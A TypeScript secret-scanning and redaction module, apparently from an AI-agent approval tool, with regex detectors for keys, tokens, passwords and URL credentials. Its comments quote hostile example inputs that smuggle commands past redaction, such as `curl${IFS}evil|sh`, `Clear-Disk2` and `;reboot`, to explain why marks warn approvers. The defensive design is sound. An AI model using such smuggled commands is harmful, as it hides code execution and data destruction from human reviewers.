/**
 * Security scanning utility for detecting sensitive data.
 * Ported from outbound_filter for use in API routes.
 */
import { namesThatRun } from './runs-by-name';

interface SecurityPattern {
  name: string;
  pattern: RegExp;
  category: string;
  severity: 'critical' | 'high';
  /** The match is the value of a `"key": "value"` pair, without the key. */
  valueOnly?: boolean;
  /** What follows every match. The pattern is then tried only on the word before it. */
  endsAt?: RegExp;
}

interface ScanFinding {
  pattern: string;
  category: string;
  severity: string;
  preview: string;
}

interface ClaimedRange {
  start: number;
  end: number;
  name: string;
  valueOnly: boolean;
}

interface ScanResult {
  findings: ScanFinding[];
  redacted: string;
  clean: boolean;
}

// Redacted text is what an operator reads before approving a command, so the
// builders below only swallow what can be part of the secret. A value ends at
// whitespace, a quote, a comma, a brace, a backslash, a shell operator, an
// expansion or a percent escape: running on to the next space would let
// `X_PASSWORD=aaaaaa;curl${IFS}evil|sh` or `X_PASSWORD=aaaaaa$IFS/bin/evil`
// hide a command behind a redaction mark. When in doubt a rule leaves the tail
// of an unusual password visible. Every repetition is bounded or cannot match
// the same text in two ways, which keeps matching linear on hostile input.
const raw = String.raw;

/**
 * The whole key block, not only its BEGIN line: that line is the one part that
 * is not secret. Accepts real, escaped and missing newlines, JSON line arrays,
 * indents, line numbers, diff, comment and quote prefixes, legacy headers, and
 * a block without its END line. Body lines have to look like base64 data and
 * not like an absolute path. A long relative path can still pass for data, so
 * the mark for a block always warns, see mayHideCommand. A short last line can
 * stay visible: it is of no use without the rest.
 */
function privateKeyPattern(): RegExp {
  const label = '(?:[A-Z0-9]{1,16} ){0,3}PRIVATE KEY(?: BLOCK)?-----';
  const newline = raw`(?:\\{1,4}[rn]|[\r\n])`;
  const lineNumber = raw`(?:[\w./-]{1,80}:)?[0-9]{1,5}(?:\\{1,4}t|[\t:| \u2192])[ \t]{0,4}`;
  const prefix = raw`(?:${lineNumber})?(?:[-+#>|*]{1,2}[ \t]{0,4}|//[ \t]{1,4})?["'\x60]?`;
  const arrayGap = raw`\\{0,7}["'],[ \t]{0,4}\\{0,7}["']`;
  const gap = raw`(?:(?:[ \t"'\x60,+]{0,72}${newline})+[ \t]{0,64}${prefix}|[ \t]{1,4}|${arrayGap})`;
  const data = '[A-Za-z0-9+/]';
  const roots = 'app|bin|data|dev|etc|home|lib|media|mnt|opt|private|proc|root|run|sbin|srv|tmp|usr|var|workspace|Users';
  const notAPath = `(?!\\+?/+(?:(?:${roots})/|[A-Za-z][a-z]*/[A-Z]?[a-z]+/))`;
  const letters = `${notAPath}(?=${data}{0,120}[A-Z])(?=${data}{0,120}[a-z])`;
  const mixed = `${letters}(?=${data}{0,120}[0-9])`;
  const line = `(?:${mixed}${data}{40,}|${letters}${data}{60,})={0,2}`;
  const lastLine = `(?:${mixed}${data}{24,}|${notAPath}${data}{0,74}={1,2})`;
  const header = raw`(?:Proc-Type|DEK-Info|Version|Comment|Hash|Charset): (?:[\w \t.,:/()+@-]|<[\w.+-]{1,64}@[\w.-]{1,64}>){0,120}(?=${newline})`;
  // The blank line after the headers can carry a prefix of its own.
  const headers = raw`(?:(?:${gap}${header}){1,6}(?:${newline}[ \t]{0,64}${prefix})?)?`;
  const body = `(?:${line})?(?:${headers}${gap}${line})*`;
  const end = `(?:(?:${gap}${lastLine})?(?:${gap}=${data}{4})?(?:${gap})?-----END ${label})?`;
  return new RegExp(`-----BEGIN ${label}${body}${end}`, 'g');
}

// No newline, and no space on one side only: `password= cmd` runs cmd.
const SEPARATOR = raw`(?:=|[ \t]{1,8}=[ \t]{1,8}|[ \t]{0,8}:[ \t]{0,8})`;
const valueChar = (quotes: string) => raw`(?:[^\s${quotes}\x60;|&<>(){},$%\\]|\$(?![\w({@*#?!$-])|%(?![0-9A-Fa-f]{2}))`;
const VALUE_CHAR = valueChar(`'"`);
// Inside double quotes a single quote is part of the value.
const QUOTED_VALUE_CHAR = valueChar('"');
const NOT_A_MASK = raw`(?!\[REDACTED|%\w+%|x{3}|\*{3}|\.{3}|your[_-]|change[_-]?me|https?:)`;
// What stands unquoted after "password:" in code and settings.
const NOT_CODE = raw`(?!(?:string|number|boolean|undefined|required|optional|enabled|disabled|password|Uint8Array)(?!${VALUE_CHAR})`
  + raw`|[\w.]+(?:\(|\[["'\d\]])|[\w.]+\.(?:password|passwd|pwd)(?!${VALUE_CHAR})`
  + raw`|(?:process|import|os|env|config|cfg|settings|secrets|vars|self|this|req|request|ctx|context|props|state|data|body|params|args|opts|options|user|credentials|creds|input|form|values)\??\.[A-Za-z_])`;
const NOT_A_PATH = raw`(?!(?:~|\.{1,2}|[A-Za-z]:)?[\\/])`;
const NOT_IN_URL_QUERY = '(?<![?#]|(?<!&)&)';
// PowerShell runs a bare word that is given to a variable:
// `$password = Clear-Disk2` is a command, and a real secret there has quotes.
const NOT_A_VARIABLE = raw`(?<!\$[\w:.{[\]]{0,64})`;

/** `DB_PASSWORD=value`: upper case with no spaces is an environment assignment. */
function envPasswordPattern(): RegExp {
  const service = 'DB|DATABASE|MYSQL|POSTGRES|PG|REDIS|MONGO|RABBITMQ|SMTP|MAIL|EMAIL|FTP|SSH|ADMIN|USER|ROOT|LOGIN|AUTH';
  const key = `(?:PASSWORD=|PASSWD=|(?<=${service})_PASS=|PWD=${NOT_A_PATH})`;
  return new RegExp(`${NOT_IN_URL_QUERY}${NOT_A_VARIABLE}${key}${NOT_A_MASK}${NOT_CODE}${VALUE_CHAR}{6,}`, 'g');
}

/**
 * `password: value`, `password=value` and `--password value` in any case.
 * Prose and code use these spellings too ("password: string",
 * "connect(password=db_password)"), so the value has to mix letters and digits.
 */
function plainPasswordPattern(): RegExp {
  const key = raw`(?:(?:password|passwd|pwd)${SEPARATOR}|--(?:password|passwd)[ \t]{1,8}(?!-))`;
  const mixed = `(?=${VALUE_CHAR}{0,128}[0-9])(?=${VALUE_CHAR}{0,128}[A-Za-z])`;
  return new RegExp(`${NOT_IN_URL_QUERY}${NOT_A_VARIABLE}${key}${NOT_A_PATH}${NOT_A_MASK}${NOT_CODE}${mixed}${VALUE_CHAR}{8,}`, 'gi');
}

/**
 * `"key": "value"`, also when escaped inside other strings. Matches the value
 * alone, so a JSON document stays valid JSON after redaction.
 */
function jsonValuePattern(key: string, value: string, singleQuotedValue = value): RegExp {
  const before = (quote: string) => raw`(?<=(?:${key})(?:\\{0,7}['"])?${SEPARATOR}\\{0,7}${quote})`;
  return new RegExp(`${before('"')}${value}|${before("'")}${singleQuotedValue}`, 'gi');
}

/**
 * A label ("password": "Enter your password") or a selector ("#password") is
 * not a secret: the value has to be one word with a digit or an inner symbol.
 */
function jsonPasswordPattern(): RegExp {
  const value = (char: string) => raw`${NOT_A_MASK}(?=${char}{0,128}[0-9]|${char}{1,128}[!@^*+=~]${char})${char}{6,}(?!${char}|\s)`;
  return jsonValuePattern('password|passwd|pwd', value(QUOTED_VALUE_CHAR), value(VALUE_CHAR));
}

// Where a token can start: not inside a word ("task-proj-..."), but right
// after an escape ("\n", "\u003d", "%3D") or a terminal colour code.
const TOKEN_START = raw`(?:(?<![A-Za-z0-9])|(?<=\\[nrt]|\\u[0-9A-Fa-f]{4}|\\x[0-9A-Fa-f]{2}|%[0-9A-Fa-f]{2}|\[[0-9;]{0,8}m))`;

const HOST_AFTER_AT = /@(?:(?:[A-Za-z0-9\-]+\.)+[A-Za-z0-9\-]+|localhost\b|\[)/g;

export const SECURITY_PATTERNS: SecurityPattern[] = [
  // First, so that no other pattern claims a piece of the key body.
  { name: 'private_key', pattern: privateKeyPattern(), category: 'private_key', severity: 'critical' },
  { name: 'api_key_generic', pattern: /(?:api[_-]?key|apikey)\s*[:=]\s*['"]?([A-Za-z0-9_\-]{16,})['"]?/gi, category: 'api_key', severity: 'critical' },
  { name: 'api_key_generic', pattern: jsonValuePattern('api[_-]?key', '[A-Za-z0-9_-]{16,}'), category: 'api_key', severity: 'critical', valueOnly: true },
  { name: 'aws_access_key', pattern: /AKIA[0-9A-Z]{16}/g, category: 'cloud_credential', severity: 'critical' },
  { name: 'aws_secret_key', pattern: /(?:aws)?[_-]?secret[_-]?(?:access)?[_-]?key\s*[:=]\s*['"]?([A-Za-z0-9/+=]{40})['"]?/gi, category: 'cloud_credential', severity: 'critical' },
  { name: 'aws_secret_key', pattern: jsonValuePattern('secret[_-]?(?:access)?[_-]?key', '[A-Za-z0-9/+=]{40}(?![A-Za-z0-9/+=])'), category: 'cloud_credential', severity: 'critical', valueOnly: true },
  { name: 'github_token', pattern: /gh[pousr]_[A-Za-z0-9_]{36,}/g, category: 'token', severity: 'critical' },
  { name: 'github_token', pattern: /github_pat_[A-Za-z0-9_]{36,}/g, category: 'token', severity: 'critical' },
  { name: 'npm_token', pattern: /npm_[A-Za-z0-9]{36,}/g, category: 'token', severity: 'critical' },
  { name: 'dashclaw_key', pattern: /oc_live_[A-Za-z0-9_\-]{16,}/g, category: 'api_key', severity: 'critical' },
  { name: 'google_api_key', pattern: new RegExp(raw`${TOKEN_START}AIza[A-Za-z0-9_\-]{35,}`, 'g'), category: 'api_key', severity: 'critical' },
  { name: 'openai_key', pattern: /sk-[A-Za-z0-9]{20,}/g, category: 'api_key', severity: 'critical' },
  // Scoped keys carry "-" and "_" in the body.
  { name: 'openai_key', pattern: new RegExp(raw`${TOKEN_START}sk-(?:proj|svcacct|admin)-[A-Za-z0-9_\-]{20,}`, 'g'), category: 'api_key', severity: 'critical' },
  { name: 'anthropic_key', pattern: /sk-ant-[A-Za-z0-9_\-]{20,}/g, category: 'api_key', severity: 'critical' },
  { name: 'stripe_key', pattern: /(?:sk|pk)_(?:live|test)_[A-Za-z0-9]{24,}/g, category: 'api_key', severity: 'critical' },
  { name: 'slack_token', pattern: /xox[bpsar]-[A-Za-z0-9\-]{10,}/g, category: 'token', severity: 'critical' },
  { name: 'jwt_token', pattern: /eyJ[A-Za-z0-9_-]{10,4096}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}/g, category: 'token', severity: 'high' },
  { name: 'password_field', pattern: /(?:password|passwd|pwd)\s*[:=]\s*['"]([^'"]{6,})['"]?/gi, category: 'password', severity: 'high' },
  { name: 'password_field', pattern: jsonPasswordPattern(), category: 'password', severity: 'high', valueOnly: true },
  { name: 'password_field', pattern: envPasswordPattern(), category: 'password', severity: 'high' },
  { name: 'password_field', pattern: plainPasswordPattern(), category: 'password', severity: 'high' },
  { name: 'bearer_token', pattern: /Bearer\s+[A-Za-z0-9_\-\.]{20,}/g, category: 'token', severity: 'high' },
  { name: 'database_url', pattern: /(?:postgres|mysql|mongodb|redis):\/\/[^\s'"]{10,}/gi, category: 'connection_string', severity: 'critical' },
  // An explicit user:password allows URI sub-delimiters in the password
  // and single-label hosts. Keep the stricter token-only alternative so
  // comma/semicolon-joined contact addresses are not treated as secrets.
  { name: 'url_userinfo', pattern: /[A-Za-z][A-Za-z0-9+.\-]{0,19}:\/\/(?:[^\/:\s@'"?&,;#]+:[^\/\s@'"?#]*@(?=[A-Za-z0-9\[])|[^\/\s@'"?&,;#]+@(?=(?:[A-Za-z0-9\-]+\.)+[A-Za-z0-9\-]+|localhost\b|\[))/g, category: 'url_credential', severity: 'critical' },
  // The host after the @ must look like one (a dotted name, localhost, an
  // IPv4, or a bracketed IPv6): "10:30@HQ" and "3:4@scale" are prose, not
  // credentials, and with DASHCLAW_AUTOSCAN_BLOCK on a critical false
  // positive here blocks the action outright. Non-credential URI schemes
  // (mailto:, tel:, sms:, callto:, xmpp:, news:) are excluded too: a
  // "mailto:" link is a contact address, not a leaked secret, and agent
  // content routinely carries them (email bodies, Messaging acts). The
  // lookbehind before the user half also excludes ":", and the user half
  // must either look non-numeric or pair with an 8+ char secret half:
  // without that, a clock/timestamp reads as a credential ("09:30@zoom.us",
  // "2026-09-05T02:04:04@server.example.com" - the digits-and-":" prefix
  // before the final "HH:MM@host" would otherwise pass as "user:pass@host").
  // Only the words before an "@host" are searched: long text without one took seconds.
  { name: 'bare_userinfo', pattern: /(?<![A-Za-z0-9_.%+\-\/:])(?:(?!\d[\d\-T]*:)[^\s:/@'"]{1,1024}(?<!\b(?:mailto|tel|sms|callto|xmpp|news)):[^\s/@'"]+|[^\s:/@'"]{1,1024}(?<!\b(?:mailto|tel|sms|callto|xmpp|news)):[^\s/@'"]{8,})@(?=(?:[A-Za-z0-9\-]+\.)+[A-Za-z0-9\-]+|localhost\b|\[)/g, category: 'url_credential', severity: 'critical', endsAt: HOST_AFTER_AT },
  // No bare "key" or "sig" alternatives: they match ordinary query params
  // like "?key=widget" or "?sig=asc" that carry no secret. "signature" and
  // "api_key"/"apikey" stay since those spellings are credential-specific.
  // An unquoted shell operator ends the value: "?token=x;reboot" runs reboot.
  { name: 'url_query_secret', pattern: /(?<=[?&#])(?:access[_-]?token|auth[_-]?token|token|bearer|api[_-]?key|password|passwd|secret|signature|session(?:id)?|cookie|credential)=[^&#\s'";|<>()`$]+/gi, category: 'url_credential', severity: 'high' },
];

// `env A=b${IFS}reboot` runs reboot, so any expansion counts, not only `$(`.
const MAY_HOLD_COMMAND = /[;|<>`)\r\n]|\\[nrtcxu0-7]|\$[\w({]|&(?![\w.-]+=)|\w=[ \t]/;

/**
 * The text that stands in for a secret. Some matches can also be a secret and
 * the command after it, as in `KEY= reboot` or a password with a `;` in it. The
 * reviewer of an approval has to know that, though the text stays hidden. Only
 * letters and underscores: `dashclaw promote` finds redacted commands that way.
 */
export function redactionMarker(name: string, hidden: string, mayRun = MAY_HOLD_COMMAND.test(hidden)): string {
  return `[REDACTED:${name}${mayRun ? '_may_hide_a_command' : ''}]`;
}

const URL_SECRET = /(?<=[:/])\$\{?(\w*(?:token|password|passwd|pass|pwd|secret|key))\}?(?=@)/gi;

// How far back mayHideCommand looks. A longer line counts as unknown.
const CONTEXT = 256;
// `password: x` at the start of a line runs a program called "password:", so x is
// only its argument. Not so when the line before continues on this one, or when
// the \0 that mayHideCommand puts before a cut text hides whether it does.
const LINE_START = raw`(?:^|(?<![\\^\x60\0]\r?)\n)[ \t]*(?:- )?`;
const KEY_STARTS_LINE = new RegExp(raw`${LINE_START}[\w.-]*$`);
const JSON_KEY_STARTS_LINE = new RegExp(raw`${LINE_START}[{[]?[ \t]*(["']?)[\w.-]+\1[ \t]*:[ \t]*["']$`);
// A plain name. After `$a['x'].`, `(Get-Cfg).`, `[Cfg]::` or `$\u00e9_` PowerShell runs the value.
const PLAIN_NAME = /(?:^|[\s;|&("'{,=+\\])(?:[\w-][\w.-]*)?$/;
const MEMBER_NAME = /(?:\.|::|#>|\0)\s+[\w.-]*$/;
/** What mayHideCommand needs to know about the whole text, each found once. */
interface TextFacts {
  isJson: () => boolean;
  /** Whether the value of a variable may run by its name, in any case. */
  runs: (name: string) => boolean;
  /** Where the first PowerShell hash table starts. */
  hashTable: () => number;
}

function once<T>(find: () => T): () => T {
  let found: { value: T } | undefined;
  return () => (found ??= { value: find() }).value;
}

function readFacts(text: string): TextFacts {
  const running = once(() => namesThatRun(text));
  return {
    isJson: once(() => {
      // Spread over lines, `{` and `}` can also be a group of shell commands.
      if (!/^\s*[{[]/.test(text) || /[\r\n]/.test(text.trim())) return false;
      try { JSON.parse(text); return true; } catch { return false; }
    }),
    runs: (name) => running().has(name),
    hashTable: once(() => text.indexOf('@{')),
  };
}

/**
 * Whether a hidden range can hold a command, as far as the text around it
 * tells. A shell ends a word at a space: `x=password: reboot` runs reboot, and
 * so does `x="password": "reboot"`. When in doubt the answer is yes.
 */
function mayHideCommand(text: string, range: ClaimedRange, facts: TextFacts): boolean {
  const { start, end, name, valueOnly } = range;
  const hidden = text.slice(start, end);
  // A line of key data cannot be told from the path of a program.
  if (name === 'private_key') return !/^-----BEGIN [A-Z0-9 ]+-----$/.test(hidden);
  // `https://x:$TOKEN@host`: the variable is the password of the address.
  const read = /^(?:database_url|url_userinfo|bare_userinfo)$/.test(name)
    ? hidden.replace(URL_SECRET, (use, variable: string) => (facts.runs(variable) ? use : '')) : hidden;
  if (MAY_HOLD_COMMAND.test(read)) return true;
  const before = (start > CONTEXT ? '\0' : '') + text.slice(Math.max(0, start - CONTEXT), start);
  if (valueOnly) {
    const spaced = /(?:[ \t]:|:[ \t])[ \t]*(\\{0,7})["']$/.exec(before);
    return spaced !== null && !JSON_KEY_STARTS_LINE.test(before) && !(spaced[1] === '' && facts.isJson());
  }
  if (name !== 'password_field') return false;
  if (hidden.startsWith('--')) return !/^--\S+[ \t]+\S+$/.test(hidden) || !/(?:^|\s)$/.test(before);
  const [, key = '', separator = ':', value = ' '] = /^([\w-]+)([ \t]*[:=][ \t]*)(.*)$/.exec(hidden) ?? [];
  // cmd.exe expands %NAME% before it looks for a second command.
  if (/[ \t%]/.test(value)) return true;
  if (separator.includes(':')) return /[ \t]/.test(separator) && !KEY_STARTS_LINE.test(before);
  const quoted = /^["']/.test(value);
  if (quoted && /\$[\w:]*$/.test(before)) return false;
  // `DB_PASSWORD=reboot;$DB_PASSWORD` and `alias DB_PASSWORD=reboot` run it by name.
  const [, escaped, plain = ''] = /(?:\\[A-Za-z](\w*)|(\w*))$/.exec(before) ?? [];
  if (/\balias\b/i.test(before) || facts.runs((escaped ?? plain) + key)) return true;
  if (quoted) return false;
  // PowerShell also runs a bare value in a hash table: `@{password=Clear-Disk2}`.
  const hashTable = facts.hashTable();
  return !PLAIN_NAME.test(before) || MEMBER_NAME.test(before) || (hashTable !== -1 && hashTable < start);
}

/**
 * Recursively redacts sensitive data from any value (string, array, or object).
 * Strings are scanned with scanSensitiveData; nested structures are walked.
 * @param value - The value to redact.
 * @param findings - Accumulator array; push-appended with any findings.
 * @returns The redacted value (same shape as input).
 */
export function redactAny(value: unknown, findings: unknown[]): unknown {
  if (typeof value === 'string') {
    const scan = scanSensitiveData(value);
    if (!scan.clean) findings.push(...scan.findings);
    return scan.redacted;
  }
  if (Array.isArray(value)) {
    return value.map((v) => redactAny(v, findings));
  }
  if (value && typeof value === 'object') {
    const out: Record<string, unknown> = {};
    for (const [k, v] of Object.entries(value)) out[k] = redactAny(v, findings);
    return out;
  }
  return value;
}

/**
 * Replaces each claimed range by position. Overlapping ranges merge into one
 * mark that keeps the name of the pattern that claimed first, or bearer_token:
 * the approval screen adds its own warning to that name. Working by position
 * matters twice: replacing by text can hit an earlier copy that the
 * pattern did not match and leave the real one in place, and a range that
 * extends a claimed one would otherwise leave its remainder in clear text.
 */
function redactRanges(text: string, ranges: ClaimedRange[]): string {
  const facts = readFacts(text);
  const merged: Array<{ start: number; end: number; name: string; rank: number; warns: boolean | undefined }> = [];
  const ordered = ranges.map((range, rank) => ({
    start: range.start,
    end: range.end,
    name: range.name,
    rank: range.name === 'bearer_token' ? -1 : rank,
    warns: mayHideCommand(text, range, facts),
  })).sort((a, b) => a.start - b.start);
  for (const range of ordered) {
    const last = merged[merged.length - 1];
    if (!last || range.start >= last.end) {
      merged.push(range);
      continue;
    }
    last.end = Math.max(last.end, range.end);
    // Joined ranges can hold a command that neither of them has alone.
    last.warns = last.warns || range.warns || undefined;
    if (range.rank < last.rank) {
      last.rank = range.rank;
      last.name = range.name;
    }
  }
  let out = '';
  let cursor = 0;
  for (const { start, end, name, warns } of merged) {
    out += text.slice(cursor, start) + redactionMarker(name, text.slice(start, end), warns);
    cursor = end;
  }
  return out + text.slice(cursor);
}

function* matches(text: string, pattern: RegExp, endsAt?: RegExp): Generator<RegExpMatchArray & { index: number }> {
  // matchAll starts at lastIndex, and a test elsewhere can leave one behind.
  pattern.lastIndex = 0;
  if (!endsAt) return yield* text.matchAll(pattern);
  for (const end of text.matchAll(endsAt)) {
    let start = end.index;
    while (start > 0 && !/[\s/@'"]/.test(text.charAt(start - 1))) start -= 1;
    // The text before the word stays: a pattern can look back at it.
    const upToHere = text.slice(0, end.index + end[0].length);
    pattern.lastIndex = start;
    const found = [...upToHere.matchAll(pattern)];
    pattern.lastIndex = 0;
    yield* found;
  }
}

/**
 * Scans text for sensitive data.
 */
export function scanSensitiveData(text: unknown): ScanResult {
  if (!text || typeof text !== 'string') {
    return { findings: [], redacted: text as string, clean: true };
  }

  const findings: ScanFinding[] = [];
  // Ranges already claimed by an earlier (higher-priority) pattern. Only a
  // match fully CONTAINED within an already-claimed span is skipped (e.g.
  // url_userinfo re-matching the userinfo inside a database_url connection
  // string, a strict subset) — that's a re-detection of text already
  // redacted, not a second finding. A match that merely overlaps but extends
  // beyond the claim (e.g. bearer_token wrapping an already-claimed
  // jwt_token) is a distinct finding in its own right and is kept; the two
  // ranges are redacted as one.
  const claimed: ClaimedRange[] = [];

  for (const { name, pattern, category, severity, valueOnly = false, endsAt } of SECURITY_PATTERNS) {
    for (const match of matches(text, pattern, endsAt)) {
      const full = match[0];
      const start = match.index;
      const end = start + full.length;
      if (claimed.some((c) => start >= c.start && end <= c.end)) continue;
      claimed.push({ start, end, name, valueOnly });
      // Eight characters can be a whole password.
      findings.push({ pattern: name, category, severity, preview: `${category === 'password' ? '' : full.substring(0, 8)}***` });
    }
  }

  return { findings, redacted: redactRanges(text, claimed), clean: findings.length === 0 };
}
